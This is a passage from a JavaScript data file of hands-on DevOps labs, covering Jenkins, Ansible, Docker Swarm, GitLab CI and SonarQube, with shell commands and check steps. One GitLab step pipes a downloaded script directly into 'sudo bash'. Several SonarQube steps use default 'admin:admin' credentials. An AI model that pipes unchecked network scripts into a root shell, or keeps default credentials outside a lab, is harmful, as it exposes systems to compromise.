                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'jenkins-pipeline',
    environment: 'linux',
    description: 'Build a declarative Jenkins pipeline with multi-stage CI for a Node.js app, running in a Docker agent with credentials.',
    objective: 'Author Jenkinsfile, configure shared library, and integrate with GitHub webhooks.',
    steps: [
      { id: '1', title: 'Install Jenkins', instruction: 'Install LTS via the official repo.', summary: 'CI engine.', whyNeeded: 'Provides controllers and agents.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'curl -fsSL https://pkg.jenkins.io/debian-stable/jenkins.io-2023.key | sudo tee /usr/share/keyrings/jenkins-keyring.asc >/dev/null', explanation: 'GPG key.' },
        { text: 'echo "deb [signed-by=/usr/share/keyrings/jenkins-keyring.asc] https://pkg.jenkins.io/debian-stable binary/" | sudo tee /etc/apt/sources.list.d/jenkins.list', explanation: 'Repo.' },
        { text: 'sudo apt-get update', explanation: 'Install. (Part 1)' },
        { text: 'sudo apt-get install -y openjdk-17-jre jenkins', explanation: 'Install. (Part 2)' }
        ], checkCommand: 'systemctl is-active jenkins', expectedOutput: 'active' },
      { id: '2', title: 'Author Jenkinsfile', instruction: 'Declarative pipeline with build/test/scan/deploy stages.', summary: 'Pipeline-as-code.', whyNeeded: 'Versioned, reviewable CI.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'cat > Jenkinsfile <<\'EOF\'\npipeline {\n  agent { docker { image \'node:20-alpine\' } }\n  options { timestamps(); ansiColor(\'xterm\') }\n  stages {\n    stage(\'Install\') { steps { sh \'npm ci\' } }\n    stage(\'Test\')    { steps { sh \'npm test -- --reporter=junit\' } post { always { junit \'**/junit.xml\' } } }\n    stage(\'Build\')   { steps { sh \'npm run build\' archiveArtifacts \'dist/**\' } }\n    stage(\'Deploy\')  { when { branch \'main\' } steps { withCredentials([string(credentialsId: \'deploy-token\', variable: \'TOK\')]) { sh \'curl -H "Authorization: Bearer $TOK" https://deploy.example.com/hook\' } } }\n  }\n}\nEOF', explanation: 'Pipeline definition.' }
        ], checkCommand: 'grep -c stage Jenkinsfile', expectedOutput: '4' },
      { id: '3', title: 'Add Credentials', instruction: 'Store deploy token in Jenkins credentials store.', summary: 'Secret handling.', whyNeeded: 'Never hardcode tokens.', pillarConnection: 'Security',
        commands: [ { text: 'echo "Use Manage Jenkins -> Credentials -> Global -> Add Secret Text with id=deploy-token"', explanation: 'UI step (or via JCasC).' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '4', title: 'Configure GitHub Webhook', instruction: 'Trigger builds via webhook.', summary: 'Push-based CI.', whyNeeded: 'Avoid polling.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'echo "GitHub repo -> Settings -> Webhooks -> https://JENKINS/github-webhook/ ; content-type application/json"', explanation: 'Webhook URL.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
      { id: '5', title: 'Run and Inspect', instruction: 'Trigger pipeline and review Blue Ocean view.', summary: 'Validate.', whyNeeded: 'Confirm green build.', pillarConnection: 'Reliability',
        commands: [ { text: 'curl -X POST http://JENKINS/job/myapp/build --user admin:TOKEN', explanation: 'Trigger.' } ], checkCommand: 'echo build-triggered', expectedOutput: 'triggered' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'ansible-webserver',
    environment: 'linux',
    description: 'Use Ansible to provision a web server fleet with Nginx, TLS, and templated config.',
    objective: 'Author inventory, playbook, roles, and Jinja2 templates idempotently.',
    steps: [
      { id: '1', title: 'Install Ansible and Bootstrap Inventory', instruction: 'Install ansible-core and define hosts.', summary: 'Control node setup.', whyNeeded: 'Ansible runs from a control node.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo apt-get install -y ansible', explanation: 'Install.' }, { text: 'cat > inventory.ini <<\'EOF\'\n[web]\nweb1 ansible_host=10.0.0.21\nweb2 ansible_host=10.0.0.22\n[web:vars]\nansible_user=ubuntu\nansible_ssh_private_key_file=~/.ssh/id_ed25519\nEOF', explanation: 'Inventory.' } ], checkCommand: 'ansible -i inventory.ini web -m ping', expectedOutput: 'pong' },
      { id: '2', title: 'Create Role Layout', instruction: 'Use ansible-galaxy to scaffold a role.', summary: 'Reusable structure.', whyNeeded: 'Roles enable composition.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'ansible-galaxy init roles/nginx', explanation: 'Scaffold.' } ], checkCommand: 'ls roles/nginx/tasks/main.yml', expectedOutput: 'main.yml' },
      { id: '3', title: 'Author Tasks', instruction: 'Install nginx, deploy site, manage service.', summary: 'Idempotent steps.', whyNeeded: 'Re-run safe.', pillarConnection: 'Reliability',
        commands: [
        { text: 'cat > roles/nginx/tasks/main.yml <<\'EOF\'\n- name: Install nginx\n  apt: { name: nginx, state: present, update_cache: yes }\n- name: Deploy site config\n  template: { src: site.conf.j2, dest: /etc/nginx/sites-available/site.conf, mode: "0644" }\n  notify: reload nginx\n- name: Enable site\n  file: { src: /etc/nginx/sites-available/site.conf, dest: /etc/nginx/sites-enabled/site.conf, state: link }\n- name: Ensure nginx running\n  service: { name: nginx, state: started, enabled: yes }\nEOF', explanation: 'Tasks.' },
        { text: 'mkdir -p roles/nginx/handlers', explanation: 'Handler. (Part 1)' },
        { text: 'cat > roles/nginx/handlers/main.yml <<\'EOF\'\n- name: reload nginx\n  service: { name: nginx, state: reloaded }\nEOF', explanation: 'Handler. (Part 2)' }
        ], checkCommand: 'ls roles/nginx/tasks/main.yml', expectedOutput: 'main.yml' },
      { id: '4', title: 'Add Jinja2 Template', instruction: 'Server block with vars.', summary: 'Templated config.', whyNeeded: 'DRY across hosts.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > roles/nginx/templates/site.conf.j2 <<\'EOF\'\nserver {\n  listen 80;\n  server_name {{ inventory_hostname }};\n  root /var/www/html;\n  index index.html;\n}\nEOF', explanation: 'Template.' } ], checkCommand: 'ls roles/nginx/templates/site.conf.j2', expectedOutput: 'site.conf.j2' },
      { id: '5', title: 'Run Playbook', instruction: 'Apply with check then for real.', summary: 'Converge fleet.', whyNeeded: 'Bring hosts to desired state.', pillarConnection: 'Reliability',
        commands: [ { text: 'cat > site.yml <<\'EOF\'\n- hosts: web\n  become: yes\n  roles: [nginx]\nEOF', explanation: 'Playbook.' }, { text: 'ansible-playbook -i inventory.ini site.yml --check', explanation: 'Dry run.' }, { text: 'ansible-playbook -i inventory.ini site.yml', explanation: 'Apply.' } ], checkCommand: 'ansible -i inventory.ini web -m shell -a "systemctl is-active nginx"', expectedOutput: 'active' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'docker-swarm-cluster',
    environment: 'linux',
    description: 'Bootstrap a 3-node Docker Swarm, deploy a stack, and roll out an update with health checks.',
    objective: 'Init swarm, join workers, deploy compose stack, perform rolling update.',
    steps: [
      { id: '1', title: 'Initialize Swarm Manager', instruction: 'Initialize the primary manager node and advertise the correct interface.', summary: 'Cluster bootstrap.', whyNeeded: 'Establishes the Raft consensus group.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker swarm init --advertise-addr $(hostname -I | awk \'{print $1}\')', explanation: 'Enables Swarm mode and sets this node as the leader.' } ], checkCommand: 'docker info | grep Swarm', expectedOutput: 'active' },
      { id: '2', title: 'Provision Worker Nodes', instruction: 'Join worker nodes to the cluster using the manager token.', summary: 'Horizontal scaling.', whyNeeded: 'Ensures compute capacity across multiple failure domains.', pillarConnection: 'Reliability',
        commands: [ { text: 'TOKEN=$(docker swarm join-token worker -q)\necho "docker swarm join --token $TOKEN manager:2377"', explanation: 'Generates the join command for worker nodes. Run this output on each worker machine to add it to the swarm.' } ], checkCommand: 'docker swarm join-token worker -q', expectedOutput: 'SWMTKN' },
      { id: '3', title: 'Deploy Scalable Web Stack', instruction: 'Deploy a multi-replica Nginx stack with health checks and resource limits.', summary: 'Declarative orchestration.', whyNeeded: 'Automates deployment and self-healing.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > stack.yml <<\'EOF\'\nversion: "3.9"\nservices:\n  web:\n    image: nginx:latest\n    deploy:\n      replicas: 6\n      update_config:\n        parallelism: 2\n        delay: 10s\n      restart_policy:\n        condition: on-failure\nEOF\ndocker stack deploy -c stack.yml app', explanation: 'Writes the stack definition and deploys it. Replicas start asynchronously — wait ~15 seconds then run docker service ls to confirm all 6 are running.' } ], checkCommand: 'docker stack ls | grep app', expectedOutput: 'app' },
      { id: '4', title: 'Configure Overlay Networking', instruction: 'Verify the ingress mesh and internal overlay network connectivity.', summary: 'Service discovery.', whyNeeded: 'Allows seamless communication across distributed nodes.', pillarConnection: 'Reliability',
        commands: [ { text: 'docker network ls | grep overlay', explanation: 'Verifies the virtual network is active.' }, { text: 'docker service inspect app_web', explanation: 'Inspects the VIP and routing mesh.' } ], checkCommand: 'docker network inspect ingress | grep "Driver\": \"overlay\""', expectedOutput: 'overlay' },
      { id: '5', title: 'Rolling Update & Rollback', instruction: 'Perform a zero-downtime image update and verify the rollout.', summary: 'Continuous Delivery.', whyNeeded: 'Ensures updates don\'t disrupt user sessions.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker service update --image nginx:mainline app_web', explanation: 'Triggers a rolling update across the cluster.' }, { text: 'docker service ps app_web', explanation: 'Monitors the status of individual task containers.' } ], checkCommand: 'docker service ls | grep app_web', expectedOutput: '6/6' },
      { id: '6', title: 'Service Logs & Health Inspection', instruction: 'Stream logs and inspect the running service to verify replica health.', summary: 'Operational visibility into distributed service output.', whyNeeded: 'Logs are the first diagnostic tool in a distributed system. Swarm aggregates output from every replica into one stream.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'docker service logs app_web --tail 20', explanation: 'Fetches the last 20 log lines across all replicas of app_web and exits — no blocking.' },
          { text: 'docker service inspect app_web --pretty', explanation: 'Displays the service spec, image, replica count, and update config in a human-readable format.' }
        ], checkCommand: 'docker service ps app_web --format "{{.CurrentState}}" | head -1', expectedOutput: 'Running' },
      { id: '7', title: 'Swarm Secrets Management', instruction: 'Create a Docker Swarm secret and mount it into the running service without redeploying.', summary: 'Zero-hardcoded-secret deployment.', whyNeeded: 'Embedding credentials in environment variables or images is a critical vulnerability. Swarm secrets are encrypted at rest and only decrypted inside the container at /run/secrets.', pillarConnection: 'Security',
        commands: [
          { text: 'echo "supersecret" | docker secret create db_password -', explanation: 'Creates an encrypted Swarm secret from stdin. The trailing dash tells Docker to read from stdin instead of a file.' },
          { text: 'docker service update --secret-add db_password app_web', explanation: 'Mounts the secret into every replica at /run/secrets/db_password without a full stack redeployment.' }
        ], checkCommand: 'docker secret ls | grep db_password', expectedOutput: 'db_password' },
      { id: '8', title: 'Node Drain & Decommission', instruction: 'Gracefully drain a node to redistribute its workloads before taking it offline for maintenance.', summary: 'Zero-downtime node removal.', whyNeeded: 'Abruptly removing a node causes task failures. Draining marks the node unavailable so the scheduler migrates all tasks to healthy nodes first.', pillarConnection: 'Reliability',
        commands: [
          { text: 'docker node ls --filter role=manager --format "{{.ID}}" | head -1', explanation: 'Print the ID of the first manager node. Copy this ID — you will use it in the next two commands.' },
          { text: 'docker node update --availability drain <NODE_ID>', explanation: 'Mark that node as drain. New tasks are not scheduled on it and existing tasks migrate to other healthy nodes.' },
          { text: 'docker node update --availability active <NODE_ID>', explanation: 'Return the node to active once maintenance is done so the scheduler can place work on it again.' }
        ], checkCommand: 'docker node ls', expectedOutput: 'Active' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'gitlab-ci-node',
    environment: 'linux',
    description: 'Build a multi-stage GitLab CI pipeline for a Node.js app with caching, artifacts, and review apps.',
    objective: 'Author .gitlab-ci.yml using stages, cache, artifacts, and rules.',
    steps: [
      { id: '1', title: 'Initialize Repo and Runner', instruction: 'Install GitLab Runner on the machine and register it with your project.', summary: 'CI executor setup.', whyNeeded: 'Pipelines need a registered runner to execute jobs.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'curl -L "https://packages.gitlab.com/install/repositories/runner/gitlab-runner/script.deb.sh" | sudo bash', explanation: 'Adds the official GitLab Runner apt repository.' },
          { text: 'sudo apt-get install gitlab-runner -y', explanation: 'Installs the GitLab Runner daemon and CLI.' },
          { text: 'sudo gitlab-runner register --url https://gitlab.com/ --token YOUR_REGISTRATION_TOKEN --executor docker --docker-image node:20 --description "node-ci-runner" --non-interactive', explanation: 'Registers the runner with your GitLab project. Replace YOUR_REGISTRATION_TOKEN with the token from Project → Settings → CI/CD → Runners → New project runner.' }
        ], checkCommand: 'gitlab-runner --version', expectedOutput: 'Version:' },
      { id: '2', title: 'Author .gitlab-ci.yml', instruction: 'Stages: install, test, build, deploy.', summary: 'Pipeline-as-code.', whyNeeded: 'Versioned CI.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > .gitlab-ci.yml <<\'EOF\'\nimage: node:20\nstages: [install, test, build, deploy]\ncache:\n  key: ${CI_COMMIT_REF_SLUG}\n  paths: [node_modules/, .npm/]\ninstall:\n  stage: install\n  script: [ "npm ci --cache .npm --prefer-offline" ]\n  artifacts: { paths: [node_modules/], expire_in: 1h }\ntest:\n  stage: test\n  script: [ "npm test -- --reporter junit > junit.xml" ]\n  artifacts: { reports: { junit: junit.xml } }\nbuild:\n  stage: build\n  script: [ "npm run build" ]\n  artifacts: { paths: [dist/] }\ndeploy:\n  stage: deploy\n  rules: [{ if: \'$CI_COMMIT_BRANCH == "main"\' }]\n  script: [ "curl -fsSL --header \\"Authorization: Bearer $DEPLOY_TOKEN\\" https://deploy.example.com/hook" ]\nEOF', explanation: 'Full pipeline.' } ], checkCommand: 'grep "image: node:20" .gitlab-ci.yml', expectedOutput: 'image: node:20' },
      { id: '3', title: 'Configure CI Variables', instruction: 'Add DEPLOY_TOKEN as masked + protected.', summary: 'Secret management.', whyNeeded: 'Avoid leaks.', pillarConnection: 'Security',
        commands: [ { text: 'echo "Project -> Settings -> CI/CD -> Variables -> Add DEPLOY_TOKEN (masked, protected)"', explanation: 'UI step.' } ], checkCommand: 'echo configured', expectedOutput: 'configured' },
      { id: '4', title: 'Push and Watch Pipeline', instruction: 'Trigger via push.', summary: 'Validate.', whyNeeded: 'See it run.', pillarConnection: 'Reliability',
        commands: [
          { text: 'git add .', explanation: 'Stage every changed file for the next commit.' },
          { text: 'git commit -m "ci: pipeline"', explanation: 'Record the staged changes as a new commit with a short message.' },
          { text: 'git push', explanation: 'Push the commit to GitLab. This is what triggers the CI pipeline to run.' }
        ], checkCommand: 'echo pushed', expectedOutput: 'pushed' },
      { id: '5', title: 'Add Merge Request Pipeline', instruction: 'Use rules to run on MRs only.', summary: 'Pre-merge validation.', whyNeeded: 'Catch regressions early.', pillarConnection: 'Reliability',
        commands: [ { text: 'echo "Add: rules: [{ if: \'$CI_PIPELINE_SOURCE == \\"merge_request_event\\"\' }]"', explanation: 'Snippet.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
      { id: '6', title: 'Security Audit Gate', instruction: 'Add an npm security audit step that fails the pipeline on high-severity vulnerabilities.', summary: 'Shift security checks left into CI.', whyNeeded: 'Shipping packages with known critical vulnerabilities is a supply-chain risk. Running npm audit in CI catches issues before they reach production.', pillarConnection: 'Security',
        commands: [
          { text: 'cat >> .gitlab-ci.yml <<\'EOF\'\naudit:\n  stage: test\n  script:\n    - npm audit --audit-level=high\nEOF', explanation: 'Appends an audit job to the test stage. --audit-level=high fails only on high/critical findings, avoiding noise from low-severity items.' }
        ], checkCommand: 'grep "npm audit" .gitlab-ci.yml', expectedOutput: 'npm audit' },
      { id: '7', title: 'Containerise the Build Artefact', instruction: 'Add a Docker build stage that packages the compiled app into an image tagged with the commit SHA.', summary: 'Produce an immutable container per commit.', whyNeeded: 'Container images are the standard deployment unit. Tagging with the commit SHA creates a direct audit trail from running code back to the exact reviewed commit.', pillarConnection: 'Reliability',
        commands: [
          { text: 'cat > Dockerfile <<\'EOF\'\nFROM node:20-alpine AS builder\nWORKDIR /app\nCOPY package*.json ./\nRUN npm ci --omit=dev\nCOPY . .\nRUN npm run build\nFROM node:20-alpine\nWORKDIR /app\nCOPY --from=builder /app/dist ./dist\nEXPOSE 3000\nCMD ["node", "dist/index.js"]\nEOF', explanation: 'Multi-stage build: the builder stage compiles, the final stage ships only the artefact — no dev toolchain or source in the production image.' },
          { text: 'cat >> .gitlab-ci.yml <<\'EOF\'\ndocker:\n  stage: build\n  image: docker:24\n  services: [docker:24-dind]\n  script:\n    - docker build -t $CI_REGISTRY_IMAGE:$CI_COMMIT_SHORT_SHA .\n    - docker tag $CI_REGISTRY_IMAGE:$CI_COMMIT_SHORT_SHA $CI_REGISTRY_IMAGE:latest\nEOF', explanation: 'Adds a Docker-in-Docker build job. $CI_REGISTRY_IMAGE and $CI_COMMIT_SHORT_SHA are built-in GitLab CI variables — no hardcoding needed.' }
        ], checkCommand: 'grep "CI_COMMIT_SHORT_SHA" .gitlab-ci.yml', expectedOutput: 'CI_COMMIT_SHORT_SHA' },
      { id: '8', title: 'Environment-Specific Deployments', instruction: 'Configure staging and production deployment jobs with a manual approval gate protecting production.', summary: 'Controlled promotion across environments.', whyNeeded: 'Auto-deploying to production without a gate is dangerous. A manual trigger on the production job gives teams time to validate staging first.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'cat >> .gitlab-ci.yml <<\'EOF\'\ndeploy-staging:\n  stage: deploy\n  environment:\n    name: staging\n    url: https://staging.example.com\n  script:\n    - echo "Deploying to staging..."\n  rules:\n    - if: \'$CI_COMMIT_BRANCH == "main"\'\ndeploy-production:\n  stage: deploy\n  environment:\n    name: production\n    url: https://example.com\n  script:\n    - echo "Deploying to production..."\n  when: manual\n  rules:\n    - if: \'$CI_COMMIT_BRANCH == "main"\'\nEOF', explanation: 'deploy-staging runs automatically on every push to main. deploy-production has when: manual — it appears in the pipeline UI but waits for a human click before executing.' }
        ], checkCommand: 'grep "when: manual" .gitlab-ci.yml', expectedOutput: 'when: manual' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'sonarqube-quality',
    environment: 'linux',
    description: 'Run SonarQube Community in Docker and scan a project with sonar-scanner; gate the pipeline on Quality Gate.',
    objective: 'Stand up SonarQube, run sonar-scanner, fail builds on gate violation.',
    steps: [
      { id: '1', title: 'Run SonarQube', instruction: 'Start the official container with persistent volumes and wait for it to fully initialize.', summary: 'Server up.', whyNeeded: 'Hosts analysis.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'docker volume create sonar_data', explanation: 'Create a named Docker volume that will hold SonarQube analysis history so it survives container restarts.' },
          { text: 'docker volume create sonar_logs', explanation: 'Create a second named volume for SonarQube logs so they persist across restarts too.' },
          { text: 'docker run -d --name sonar -p 9000:9000 -v sonar_data:/opt/sonarqube/data -v sonar_logs:/opt/sonarqube/logs sonarqube:community', explanation: 'Starts the SonarQube Community container in the background.' },
          { text: 'echo "Waiting for SonarQube to initialize (up to 90s)..."', explanation: 'Print a status message so you know the wait is starting.' },
          { text: 'until curl -s "http://localhost:9000/api/system/status" | grep -q \'"status":"UP"\'; do sleep 10; printf "."; done', explanation: 'Poll the SonarQube status API every 10 seconds until it reports UP. SonarQube typically takes 60–90 seconds to start.' },
          { text: 'echo " Ready!"', explanation: 'Print a confirmation that SonarQube finished starting so the next steps can run.' }
        ], checkCommand: 'curl -s "http://localhost:9000/api/system/status" | grep -o \'"status":"UP"\'', expectedOutput: '"status":"UP"' },
      { id: '2', title: 'Generate Token', instruction: 'Create a project and capture a user token for the scanner.', summary: 'Auth.', whyNeeded: 'sonar-scanner requires a token to authenticate API calls.', pillarConnection: 'Security',
        commands: [
          { text: 'curl -u admin:admin -X POST "http://localhost:9000/api/projects/create?name=demo&project=demo"', explanation: 'Creates a new project named demo in SonarQube.' },
          { text: 'curl -s -u admin:admin -X POST "http://localhost:9000/api/user_tokens/generate?name=ci" | python3 -c "import sys,json; t=json.load(sys.stdin)[\'token\']; open(\'.sonar-token\',\'w\').write(t); print(\'Token saved to .sonar-token\')"', explanation: 'Generates a CI token and saves it to .sonar-token so it persists across terminal sessions. Step 4 reads this file — do not delete it.' }
        ], checkCommand: 'ls .sonar-token', expectedOutput: '.sonar-token' },
      { id: '3', title: 'Configure sonar-project.properties', instruction: 'Define keys and sources.', summary: 'Scanner config.', whyNeeded: 'Tells scanner what to analyze.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > sonar-project.properties <<\'EOF\'\nsonar.projectKey=demo\nsonar.host.url=http://localhost:9000\nsonar.sources=src\nsonar.javascript.lcov.reportPaths=coverage/lcov.info\nsonar.qualitygate.wait=true\nEOF', explanation: 'Creates the scanner config file. sonar.qualitygate.wait=true makes the scanner exit non-zero if the quality gate fails — essential for blocking bad code in CI.' } ], checkCommand: 'grep -c "sonar.projectKey" sonar-project.properties', expectedOutput: '1' },
      { id: '4', title: 'Run sonar-scanner', instruction: 'Use the official Docker image to scan the project and upload results.', summary: 'Analysis.', whyNeeded: 'Pushes source metrics to SonarQube for gate evaluation.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'cat .sonar-token', explanation: 'Print the token saved in step 2 so you can copy it. In a real pipeline you would export it into a SONAR_TOKEN environment variable.' },
          { text: 'docker run --rm --network host -e SONAR_TOKEN="$(cat .sonar-token)" -v $PWD:/usr/src sonarsource/sonar-scanner-cli', explanation: 'Run the SonarQube scanner in a container. --network host lets the scanner reach SonarQube on localhost:9000. The token is read from .sonar-token inline.' }
        ], checkCommand: 'curl -s "http://localhost:9000/api/qualitygates/project_status?projectKey=demo" | grep -o \'"status":"[A-Z]*"\'', expectedOutput: '"status":"' },
      { id: '5', title: 'Fail on Gate', instruction: 'qualitygate.wait=true returns non-zero on failure.', summary: 'Pipeline gate.', whyNeeded: 'Block bad code.', pillarConnection: 'Reliability',
        commands: [ { text: 'echo "scanner exits non-zero when status=ERROR"', explanation: 'Behavior note.' } ], checkCommand: 'echo gate-enforced', expectedOutput: 'gate-enforced' },
      { id: '6', title: 'Custom Quality Gate', instruction: 'Create a strict quality gate via the API that enforces a minimum code coverage threshold.', summary: 'Define pass/fail criteria for code quality.', whyNeeded: 'The default gate only checks for new bugs. Adding a coverage threshold catches test suites that are too thin to catch real regressions.', pillarConnection: 'Reliability',
        commands: [
          { text: 'curl -u admin:admin -X POST "http://localhost:9000/api/qualitygates/create?name=StrictGate"', explanation: 'Creates a new quality gate named StrictGate.' },
          { text: 'curl -s -u admin:admin "http://localhost:9000/api/qualitygates/show?name=StrictGate" | grep -o \'"id":[0-9]*\' | head -1', explanation: 'Look up the numeric ID of the StrictGate quality gate. Copy the digits after "id": for the next command.' },
          { text: 'curl -u admin:admin -X POST "http://localhost:9000/api/qualitygates/create_condition?gateId=<GATE_ID>&metric=coverage&op=LT&error=80"', explanation: 'Add a condition to the StrictGate: fail the build when test coverage drops below 80%. Replace <GATE_ID> with the ID from the previous command.' },
          { text: 'curl -u admin:admin -X POST "http://localhost:9000/api/qualitygates/set_as_default?name=StrictGate"', explanation: 'Sets StrictGate as the default applied to all new projects.' }
        ], checkCommand: 'curl -s -u admin:admin "http://localhost:9000/api/qualitygates/show?name=StrictGate" | grep -o StrictGate', expectedOutput: 'StrictGate' },
      { id: '7', title: 'Branch Analysis Configuration', instruction: 'Configure sonar-project.properties to analyse feature branches separately so each developer gets per-branch feedback.', summary: 'Per-branch quality tracking.', whyNeeded: 'Analysing only the main branch means regressions slip in via unreviewed PRs. Branch analysis gives immediate feedback on each developer\'s own branch before merge.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'cat >> sonar-project.properties <<\'EOF\'\nsonar.branch.name=feature/my-branch\nEOF', explanation: 'Adds a branch name property. In CI, replace the value with the $CI_COMMIT_REF_NAME environment variable so each pipeline run analyses its own branch.' }
        ], checkCommand: 'grep "sonar.branch.name" sonar-project.properties', expectedOutput: 'sonar.branch.name' },
      { id: '8', title: 'Export Issues Report', instruction: 'Pull the latest analysis results from the SonarQube API and save them as a JSON artefact for audit records.', summary: 'Archive scan results for traceability.', whyNeeded: 'Scan results in SonarQube are lost if the server is reset. Exporting as a CI artefact creates a permanent record tied to the commit.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'curl -s -u admin:admin "http://localhost:9000/api/issues/search?projectKeys=demo&severities=CRITICAL,BLOCKER&ps=50" -o issues-report.json', explanation: 'Downloads all critical and blocker issues for the demo project into a local JSON file.' },
          { text: 'python3 -c "import json; d=json.load(open(\'issues-report.json\')); print(f\'Total issues: {d[\\\"total\\\"]}\') "', explanation: 'Parses the report and prints the total count — useful as a build summary line in the CI log.' }
        ], checkCommand: 'ls issues-report.json', expectedOutput: 'issues-report.json' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'packer-images',
    environment: 'linux',
    description: 'Build a hardened AWS AMI with HashiCorp Packer using shell provisioners and Ansible.',
    objective: 'Author HCL2 template, provision, and validate the resulting AMI.',
    steps: [
